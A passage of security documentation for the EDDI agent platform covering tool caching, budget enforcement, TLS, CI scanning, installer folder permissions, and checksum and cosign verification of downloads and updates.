- **Unparseable tokens fail safe:** a `toolCacheScopes` value that does not parse resolves to `user` and is logged at WARN — never to `defaultToolCacheScope`, so a typo in an override that was written to *narrow* one tool cannot promote it onto a `global` partition
- **Behaviour:** A cached result is only ever served back inside its own partition. With the default `user` scope, one authenticated user's tool result is never returned to another. Set a tool to `global` only when its result depends purely on its arguments and never on who is asking — that is an explicit, per-tool opt-in to cross-user reuse
- **Expiry:** Each entry expires on its own per-tool TTL, measured from the write (`datetime` 60s, `weather` 300s, `news` 600s, `websearch` 1800s, `webscraper` 1h, `pdfreader`, `dataformatter` and `textsummarizer` 24h, `calculator` 7 days, 300s for tools with no table entry — see `GET /llm/tools/cache/ttl/{toolName}`). The TTL is matched against the dispatch name first and the slug second, so `searchNews` gets the `news` entry rather than its tool's `websearch` entry. Size-based eviction (`tool-results` holds 10 000 entries) is the secondary bound. A stale or poisoned result cannot outlive its TTL

### Cost Tracking

- **Configuration:** `enableCostTracking` (default `true`), `toolPricing` (per-call price overrides), `maxBudgetPerConversation` (no default — unlimited), `enforceBudget` (default `true`, deployment fallback `eddi.tools.budget.enforce-by-default`)
- **Scope:** `maxBudgetPerConversation` bounds **tool** cost only. LLM token spend is governed separately and per run by the model cascade's `maxCostPerRun`; the two are not summed
- **Pricing:** default per-call prices are keyed on the built-in slug (`webscraper` $0.002, `websearch` $0.001 — $0.005 when `eddi.tools.websearch.provider` is `brave` or `google` — `pdfreader` $0.001, `weather` $0.0005; `calculator`/`datetime`/`dataformatter`/`textsummarizer` free). Everything else — http, mcp, a2a, dynamic — is $0.00 until priced via `toolPricing`, which accepts a slug or a dispatch name (dispatch name wins). Operator-supplied prices are clamped at 0.0, so a negative value cannot credit a conversation and make a ceiling unreachable
- **`enableCostTracking: false` does not switch an enforced ceiling off:** a task with an enforced `maxBudgetPerConversation` still records each call's charge, because the ceiling is checked against those charges; without them it would never be reached
- **Eviction:** To prevent unbounded memory growth, the tracker caps per-conversation entries at 10 000 and evicts the oldest ~10% when the limit is reached
- **Behaviour:** Enforcement is the **default** (6.6.0, security review finding M8). A configured `maxBudgetPerConversation` is checked *before* each call using `<=` — the call that crosses the ceiling completes and the next one returns `Error: Budget exceeded for conversation <id>` to the LLM. Opting out — `enforceBudget: false` per task, or `eddi.tools.budget.enforce-by-default=false` per deployment — keeps cost tracking and reporting and turns the refusal off; every task whose ceiling is opted out is named once in a WARN rather than lapsing silently, and the MCP `get_agent`/`deploy_agent` tools report the effective default as `toolBudgetEnforcedByDefault`. Until 6.6.0 this was an opt-in whose deployment key was not declared, so every stored ceiling was advisory

### Configuration Example

```json
{
  "tasks": [
    {
      "actions": ["help"],
      "type": "openai",
      "enableBuiltInTools": true,
      "enableRateLimiting": true,
      "defaultRateLimit": 100,
      "toolRateLimits": { "websearch": 30, "weather": 50 },
      "enableToolCaching": true,
      "enableCostTracking": true,
      "toolPricing": { "websearch": 0.005 },
      "maxBudgetPerConversation": 5.0,
      "enforceBudget": true,
      "parameters": {
        "apiKey": "...",
        "modelName": "gpt-6.2-sol",
        "systemMessage": "You are a helpful assistant."
      }
    }
  ]
}
```

---

## Conversation Coordinator — Sequential Processing

The `ConversationCoordinator` ensures that messages for the same conversation are processed **sequentially**, preventing race conditions in conversation state. The `isEmpty()` → `offer()` → `submit()` sequence is wrapped in a `synchronized` block to prevent two concurrent requests from both being submitted to the thread pool simultaneously.

Different conversations are processed **concurrently** — only same-conversation messages are serialised.

---

## HTTP Call Content-Type Handling

The `ApiCallExecutor` uses strict equality (`equals`) rather than prefix matching (`startsWith`) when checking the `Content-Type` header against `application/json`. This prevents content types like `application/json-patch+json` from being incorrectly deserialised as standard JSON.

---

## Recommendations for New Tools

When adding a new tool to EDDI:

1. **Send all outbound HTTP through `OutboundHttp`** (`@Inject OutboundHttp`, `OutboundRequest.get(Profile.DEFAULT, uri)`, with a `BodyMode` that caps the body). It applies the SSRF policy to the URL and every redirect hop; never build an `HttpClient` yourself. Call `UrlValidationUtils.validateUrl()` directly only where you cannot use `OutboundHttp`
2. **Never use `ScriptEngine`** or any form of dynamic code evaluation
3. **Add `@Tool` annotations** with clear descriptions so the LLM understands the tool's purpose and constraints
4. **Write unit tests** that specifically verify rejection of malicious inputs (SSRF URLs, injection strings)
5. **Route execution through `ToolExecutionService`** to inherit rate limiting, caching, and cost tracking

---

## TLS Requirements

EDDI does not enforce TLS directly — it is designed to run behind a reverse
proxy (nginx, Traefik, Caddy, cloud load balancer) that handles TLS
termination.

**For regulated deployments (HIPAA, EU AI Act)**, all traffic to and from
EDDI must be encrypted in transit. A compliance startup warning is logged
if no TLS certificate is detected.

### Option 1: TLS at Reverse Proxy (Recommended)

Configure your reverse proxy to terminate TLS and forward traffic to EDDI
on `localhost:7070`. This is the standard production pattern.

**Offer hybrid post-quantum key exchange (`X25519MLKEM768`) and TLS 1.3 at the
proxy.** It decides what every browser and API client gets, and traffic recorded
today with a classical key exchange can be decrypted later. The proxy needs OpenSSL
3.5 or later, or BoringSSL. How to set and verify it, and which certificates to
present: [Cryptography → Operator guidance](cryptography.md#operator-guidance).

**HSTS.** Once the public origin is https only, set
`eddi.security.hsts.enabled=true` (`EDDI_SECURITY_HSTS_ENABLED`): every response then
carries `Strict-Transport-Security: max-age=31536000` (`eddi.security.hsts.max-age`), so
a browser that has seen the origin once refuses plain http to it afterwards. It is off by
default because EDDI usually serves plain http behind the proxy; the Helm chart turns it
on when `ingress.tls` is set, and the GCP provisioner's nginx sends it itself. Add
`includeSubDomains`/`preload` at the proxy if the whole domain is https-only.

### Option 2: TLS Directly in Quarkus

```properties
quarkus.http.ssl.certificate.files=/path/to/cert.pem
quarkus.http.ssl.certificate.key-files=/path/to/key.pem
quarkus.http.ssl-port=8443
# Required. Configuring TLS does not switch plaintext off: quarkus.http.insecure-requests
# defaults to `enabled`, so port 7070 keeps serving cleartext alongside 8443.
quarkus.http.insecure-requests=disabled
```

The groups the server offers are the JVM's defaults: with the production image's JDK a
client that supports it negotiates `X25519MLKEM768`. A `jdk.tls.namedGroups` setting
changes the list for the whole JVM, this server included. See
[Cryptography → TLS key exchange](cryptography.md#tls-key-exchange) and
[Operator guidance](cryptography.md#operator-guidance).

### Internal Traffic

If EDDI and its database run on the same host or within a private network,
internal traffic may be unencrypted. However, HIPAA deployments should
evaluate whether this meets their security requirements.

---

## Supply Chain & CI/CD Security

EDDI's CI/CD pipeline enforces multiple automated security gates before any code reaches production. All GitHub Actions are **SHA-pinned** to immutable commit hashes to prevent supply-chain attacks via tag hijacking.

### Security Scanning Pipeline

| Tool | Type | Scope | Mode | Override |
|------|------|-------|------|----------|
| **CodeQL** | SAST | Java source code; the shipped UI sources (`.github/codeql/codeql-ui.yml`) | Blocking (PR) + weekly deep scan | N/A |
| **Trivy** | CVE scanning | Filesystem deps + Docker image | Blocking (CRITICAL/HIGH) | `.trivyignore` |
| **Gitleaks** | Secret scanning | The commits each push or PR adds | Blocking | `.gitleaksignore` (taken from the base branch, so a PR cannot allowlist itself) |
| **CycloneDX** | SBOM | Maven dependency tree + both UIs’ npm production dependencies | Artifact generation | N/A |
| **Jazzer** | Fuzz testing | PathNavigator, MatchingUtilities, SafeJsonExpression | JUnit integration | N/A |

> **DAST is intentionally absent.** A ZAP API scan used to live in `ci.yml` and was removed rather than kept as decorative coverage: it ran *after* the image was pushed, it scanned an instance started with `EDDI_SECURITY_ALLOW_UNAUTHENTICATED` (so the authorization layer under test was switched off), and it ran passive-only with `fail_action: false`. Re-adding it means fixing all three at once — build the image in a job that does not push, stand up Keycloak, drive an authenticated OpenAPI scan against it, and gate the publish job on the result.

### Override Files

For audited false positives, EDDI provides override files at the repository root:

- **`.trivyignore`** — Suppress specific CVEs with mandatory justification comments
- **`.gitleaksignore`** — Suppress specific Gitleaks fingerprints with justification

Both files should be reviewed periodically to ensure suppressions remain valid.

### Dependency Advisories Assessed and Not Overridden

Advisories in a BOM-managed dependency that were analysed and found unreachable, so the
version follows the Quarkus BOM. Record the reasoning here so it is not redone, and revisit
it when the code path it depends on changes.

- **MongoDB Java driver, JAVA-6267 / CVE-2026-141347** (class loading driven by a document's
  discriminator in POJO decoding): assessed on 2026-12-16 as not reachable, and since then no
  longer open, because `pom.xml` pins the whole driver to 5.16.0, which has the fix. Keep the
  pin until the Quarkus BOM manages 5.16.0 or later. The assessment rested on EDDI registering
  no `PojoCodecProvider` and using no `@BsonDiscriminator`.

### Install Folder Permissions

The install folder (`EDDI_DIR` / `-EddiDir`, by default `~/.eddi`) holds the `eddi` command and
the compose files, and it is on your `PATH`. Whoever can write there can run programs as you, so
both installers check it before they read or run anything from it:

- **Windows** — only you, SYSTEM and Administrators may open the folder. A missing folder is
  created that way. An existing install that is open to other accounts (every folder created
  directly on a drive, such as `C:\eddi`, inherits change rights for all users) is repaired, with a
  list of the files to look through. Your home folder is private already and stays as it is.
- **Linux and macOS** — the folder must be yours and only you may write to it. It stays readable,
  because the containers read the mounted files as other users.

On Linux and macOS the installer also looks at the folders above it, along the path you gave and at
the place its links lead to. It warns, and carries on, when one of them belongs to another account
or can be changed by every account (a sticky folder such as `/tmp` is fine), because whoever
controls it could put another folder in place of yours. It does not report a folder above that only
a group can change; if yours has such a folder and you do not trust the group, use a folder in your
home.

The installer stops, with nothing changed, where repairing could be wrong: the folder or a file in
it belongs to another account, the folder is a link, it is open to others and holds links or files
that are not from EDDI, or a folder above it can be renamed by other accounts. The message names the
command to run or another folder to use.

`eddi update` does not do this check. **Repair an install made with an earlier installer** with the
current installer's repair mode. It changes permissions only: no setting, no download, and EDDI may
be stopped or running.

```powershell
.\install.ps1 -RepairPermissions -EddiDir C:\eddi
```

```bash
EDDI_DIR=/opt/eddi bash install.sh --repair-permissions
```

Without `-EddiDir` / `EDDI_DIR` it repairs `~/.eddi`. It ends with an error when the folder is not
fully protected afterwards. Do not run the whole installer again just for this: on a stopped install
it asks for (or, unattended, takes from its options and defaults) the database, sign-in and
monitoring again instead of keeping the earlier choices.

By hand, on Windows (`whoami /user` prints your SID). The first command removes rules that name other
accounts, which `/grant:r` alone would keep:

```powershell
icacls C:\eddi /reset
icacls C:\eddi /inheritance:r /grant:r "*<your SID>:(OI)(CI)F" "*S-1-5-18:(OI)(CI)F" "*S-1-5-32-544:(OI)(CI)F"
icacls C:\eddi\* /reset /T
```

On Linux and macOS: `chmod -R go-w <folder>`.

### Installer Downloads

`install.sh` and `install.ps1` fetch the compose files, the Keycloak realm and login
theme, and the monitoring configuration from `raw.githubusercontent.com` at a git ref
(`EDDI_BRANCH`; by default the newest release tag). Each release now publishes a
`SHA256SUMS` asset — the release job in `ci.yml` hashes those files at the tag — and when
the ref is a release tag the installers check every downloaded file against it and refuse
one whose hash differs. A ref without the asset (`main`, a branch, a release published
before it existed) still installs, with a warning that only TLS vouches for the files; an
unlisted file is warned about, not refused. Files of the same name lying beside the installer
are not used, and the installer says so; `--local` / `-Local`, or `EDDI_LOCAL_FILES=true` for
an offline install, takes them instead, unchecked. The installers do not verify themselves —
fetch `install.sh` from a release tag rather than `main` for a pinned install; the release
job lists `install.sh` in the `SHA256SUMS` too, so `shasum -a 256 install.sh` can be compared
with it. `eddi update` runs the same verification: the bash CLI carries its own copy of the
functions and the Windows `eddi.cmd` hands the download to the generated `eddi-fetch.ps1`,
which embeds the installer's functions. Every compose file and monitoring asset is fetched
and checked before any is moved into place, with one exception: files generated on the
machine itself are kept as they are and never downloaded — `docker-compose.local.yml` (the
checkout's overlay on a `--local` install) and `docker-compose.override.yml` (written by the
GCP provisioner with the HTTPS issuer and proxy settings, and listed in `COMPOSE_FILES`).
Neither pins an image, so neither has to match the selected ref. Optional Grafana provisioning files (the files inside the
`grafana-provisioning/*` directory mounts) are a second exception on both update paths: one
the selected ref answers with HTTP 404 for is skipped, and an installed copy, which may come
from an earlier ref, stays in place; any other failure to fetch one refuses the update. A
checksum mismatch, a file whose hash cannot be computed, or, when
`cosign` is installed, a list whose signature does not verify stops the update with nothing
changed (without `cosign` the unsigned list is used, as described below). One case
installs without any checksum check: on the bash CLI, when the selected release is older
than 6.6.0 (the first that signs its `SHA256SUMS`) and the host has neither `sha256sum` nor
`shasum`, the update prints a warning and installs the downloaded files unverified; from
6.6.0 on the same host is refused. (The Windows path always has `Get-FileHash`.) If a move fails
part-way, the update tries to restore every file already replaced before it stops. A
restore can fail too: both update paths then name each file they could not restore, keep
its original beside it as `<file>.eddi-old` and record no version or ref — move each
`.eddi-old` back over its file before running EDDI again; until then the next `eddi update`
refuses to start. Each run stages its downloads under its own name
(`<file>.<pid>.tmp`, `<file>.<pid>.download`).

**Running two `eddi update`s at the same time is not supported.** There is no lock: run one
update at a time per installation. **An update killed while it is replacing files** (Ctrl+C,
SIGTERM, a lost SSH session, a power cut) is not rolled back: it can leave originals as
`<file>.eddi-old`, some files already replaced, and the version and ref of the previous
update still recorded. To recover, find every backup under the install directory
(`EDDI_DIR`, by default `~/.eddi`) with `find ~/.eddi -name '*.eddi-old'` (PowerShell:
`Get-ChildItem -Recurse -Filter *.eddi-old $HOME\.eddi`) and move each one back over its
file: `mv -f <file>.eddi-old <file>` (PowerShell: `Move-Item -Force <file>.eddi-old <file>`).
Then run `eddi update` again with the same arguments (the same `--eddi-version`, if one was
given): that also records the version and ref an update killed after its last move did not
get to write. Move the backups back first: the next update refuses to start
while a backup of a file it would replace exists, but it does **not** look for backups of
optional Grafana provisioning files the selected ref no longer carries (HTTP 404, skipped
as above), so such a leftover is only found by the search. An install
pinned to a release (a version tag, or
`latest` resolved to one) **refuses** to fall back to `main` when the lookup of the newest
release fails — retry, name a version, or choose `main` on purpose by setting
`EDDI_BRANCH` to `main` for that one run: `EDDI_BRANCH=main eddi update` (bash),
`set "EDDI_BRANCH=main" & eddi update & set "EDDI_BRANCH="` (Windows cmd; the quotes stop
a trailing space being stored in the value, `eddi.cmd` trims one anyway, and the last
command clears the variable, which otherwise stays set for that cmd session) or `& { $previousBranch = $env:EDDI_BRANCH; try { $env:EDDI_BRANCH = 'main'; eddi update } finally { $env:EDDI_BRANCH = $previousBranch } }`
(PowerShell; restores the previous value, and assigning `$null` removes the variable when it was unset). A required file that cannot be downloaded also
refuses the update: nothing is replaced, and the recorded version and ref stay as they were. The GCP provisioner
(`gcp/provision-vm.sh`) defaults `--eddi-branch` to `--eddi-version`'s tag or the
newest stable release instead of `main`, and stops before creating anything when that
lookup fails (`--eddi-branch=main` installs `main` on purpose); on the VM it downloads `install.sh` to a file and, for a release tag, compares
it with that release's `SHA256SUMS` before running it as root. A mismatch stops it, and a
release whose `SHA256SUMS` cannot be downloaded or does not list `install.sh` stops it too
(fail closed; reboot the VM to retry a failed download). The VM also installs a pinned
`cosign` and checks that the list carries the signature of the EDDI release workflow at that
tag (releases from 6.6.0 on are signed; an older one is used with a warning). A VM that starts from a
branch or an older release gets `cosign` too, so that a later `eddi update` can check signatures; if
it cannot be installed there, the log warns and the next boot tries again. For an old release that never
listed `install.sh`, opt in explicitly when provisioning (this never skips the signature of a release
from 6.6.0 on):
`EDDI_ALLOW_UNVERIFIED_INSTALLER=true ./gcp/provision-vm.sh create …` — the VM then logs a
warning and runs the installer with TLS as the only check, as it always does for a ref that
is not a release. It also validates
`--eddi-version` and `--eddi-branch` with the installer's own patterns, creates the VM with
no service account and no scopes (nothing on it calls a Google API), and with `--https` opens
no direct EDDI port, binds EDDI to the VM's loopback so nginx on 443 is the only way in, and
replaces the loopback redirect URIs and the `+` web origin of the `eddi-frontend` client with
the public origin instead of adding to them. It does that first: the public site is
enabled only once Keycloak has accepted the client change, and the override that
points EDDI's token issuer and Keycloak's hostname at the public domain is written and
applied only after the site is live. A run that stops at either step leaves the issuer,
the hostname and the running stack as they were; when nginx rejects the site, the
client's previous redirect URIs and web origins are put back. The startup script runs
again on every boot. On such a re-run the public site an earlier run enabled stays up
while the installer is downloaded and verified and the client is rechecked, so a
transient failure there (GitHub, `SHA256SUMS`, the external IP lookup, the Keycloak
admin API not answering) leaves the VM serving HTTPS as before and ends the run with an
error. The site is taken down only when the run reads the client from Keycloak, finds
`localhost` redirect URIs or web origins (or `+`) on it, and cannot remove them; or when
no certificate can be obtained and the existing one expires within a day. Before any
admin password is sent to a local port, Docker must report this installation's running
container with that host port bound on `127.0.0.1` or `0.0.0.0` (`docker port`). The
installers do not rely on `docker ps --filter publish=` for this: whether it matches the
host or the container port has differed between Docker versions, and it ignores the
address the port is bound to.

**Known limits.** Two guarantees are narrower than they may look:

- **`eddi update` replaces files all-or-nothing, but not the installed release as a
  whole.** The rollback covers moving the compose files and assets into place. Recording
  and activating the release are later, separate steps: the bash CLI deletes the
  `.eddi-old` backups, then writes `EDDI_VERSION` to `.env` and `EDDI_BRANCH` to
  `.eddi-config`, then runs `docker compose pull` and `up -d`; on Windows `eddi-fetch.ps1`
  deletes its backups before it returns, and `eddi.cmd` then records the ref and starts the
  stack. An update interrupted between those steps leaves the new files with the previous
  version and ref recorded, and a failed `pull` or `up` leaves the new version and ref
  recorded ahead of the containers still running. `eddi start` and `eddi restart` do not
  detect either. Recover by running `eddi update` again with the same arguments: it fetches
  the files, records the version and ref, and activates them. On an installation that
  tracks `latest`, that retry looks the newest release up again, so if a release was
  published in between it completes the update to that newer release rather than the one
  the interrupted run had selected; pass `--eddi-version=<tag>` to finish a specific one.
- **The GCP HTTPS setup is ordered, not transactional.** Its three changes — the
  `eddi-frontend` client in Keycloak, the public nginx site, the Compose override with the
  public issuer and hostname — are applied one after the other, and only the first gates
  the others. When the client update gets no 204, the run reads the client back and
  carries on if the update was in fact applied. When even that read fails (Keycloak
  applied the update but the admin API stopped answering), the client has lost its
  `localhost` redirects while the site stays unpublished: a `localhost` sign-in through
  the SSH tunnel then fails until a re-run succeeds, which recognises the applied change. After an acknowledged update the
  site is public before the override is applied, so a failed `docker compose` restart
  leaves the public site and the restricted client while the stack is down or still on the
  loopback issuer, and the run stops with an error. Readiness is checked through nginx on 443, so it
  confirms that the public site serves and EDDI answers behind it; when that fails within
  five minutes of the restart, the run also ends with an error and prints no success
  message, with the site already enabled. A re-run whose re-rendered site nginx rejects
  puts the previous site back and keeps serving it; a first run withdraws the site (or
  stops nginx, if it cannot reload without it) before it gives the client its `localhost`
  redirects back. In each case fix the cause and re-run the startup script
  (`sudo google_metadata_script_runner startup`).

The checksum list is signed too. A `SHA256SUMS` on its own proves only that the files
match whatever list the release carries; whoever could replace one release asset could
replace both. The release job therefore signs it with cosign **keyless**, the same way the
Docker image is signed: GitHub Actions' OIDC token gets a short-lived Fulcio certificate
naming the workflow that ran, and the signature is logged in the public Rekor transparency
log. The Sigstore bundle is attached as `SHA256SUMS.sigstore.json`, after the job has
verified it against the identity below. When `cosign` is on `PATH`, both installers verify
the list before they trust any hash in it and refuse to install from a list that does not
verify. The certificate must name `https://github.com/labsai/EDDI/.github/workflows/ci.yml`
at `refs/tags/<the release tag>`, issued by `https://token.actions.githubusercontent.com`.
Without `cosign` they print one warning line and go on with the unsigned list. A release
before 6.6.0, the first one signed, has no bundle and is used unsigned, with a warning. For
6.6.0 and later (pre-releases included) a `SHA256SUMS` that cannot be fetched always stops the
install, and so does a missing bundle **when `cosign` is installed** — a missing signature on a
signed release is indistinguishable from a removed one. Without `cosign` the bundle is not
fetched at all, whatever the version. To
check a release by hand:

```bash
cosign verify-blob --bundle SHA256SUMS.sigstore.json \
  --certificate-identity https://github.com/labsai/EDDI/.github/workflows/ci.yml@refs/tags/<tag> \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com \
  SHA256SUMS
```

### Fuzz Testing

Security-critical input parsers are tested with [Jazzer](https://github.com/CodeIntelligenceTesting/jazzer) coverage-guided fuzzing:

- **`PathNavigator`** — Safe path navigation (replaced OGNL). Fuzz targets: `getValue`, `setValue`, arithmetic paths
- **`MatchingUtilities`** — Condition evaluation for DynamicValueMatcher
- **`SafeJsonExpression`** — The evaluator of the `expression` output guardrail. Fuzz targets: random expressions, and fixed expressions over random JSON

In CI, fuzz tests run as standard JUnit regression tests. For deep coverage-guided fuzzing locally:

```bash
./mvnw test -Dtest=PathNavigatorFuzzTest \
  -Djazzer.instrument=ai.labs.eddi.utils.PathNavigator
```

### Secrets in the Container Environment

The image's start script (`run-java.sh`) logs the complete Java command line at startup, built from
`JAVA_OPTS` and `JAVA_OPTS_APPEND`. It masks only keys whose name contains `password`, and no
setting disables the line. Never put a credential in a `-D...` system property there. In particular,
`-Dmongodb.connectionString=...` writes the database user and password into the container log, and
from there into any log aggregator.

Provide the connection string through the `MONGODB_CONNECTIONSTRING` environment variable, injected
from a secret store (ECS `secrets`, a Kubernetes `Secret`, Docker secrets). Environment variables
are not printed by the script. See [Kubernetes](kubernetes.md) for the secret-based layout and
[Upgrading from 5.x](upgrading-from-5x.md#keep-the-connection-string-out-of-the-java-command-line).

### Docker Image Security

- Trivy scans the built Docker image for CRITICAL/HIGH CVEs **before** pushing to Docker Hub
- Red Hat Preflight checks verify container certification compliance (labels, licenses)
- Security headers are validated against the running container in the smoke test

---

## See Also

- [LangChain Integration](langchain.md) — Full agent configuration reference
- [Human-in-the-Loop](hitl.md) — Gating tool calls on human approval
- [Architecture](architecture.md) — EDDI's lifecycle pipeline and concurrency model
- [Metrics](metrics.md) — Monitoring tool execution performance
- [HIPAA Compliance](hipaa-compliance.md) — HIPAA deployment guide
- [EU AI Act Compliance](eu-ai-act-compliance.md) — EU AI Act compliance
- [Compliance Data Flow](compliance-data-flow.md) — Data flow diagram for auditors
- [Cryptography](cryptography.md) — Algorithm inventory and post-quantum readiness
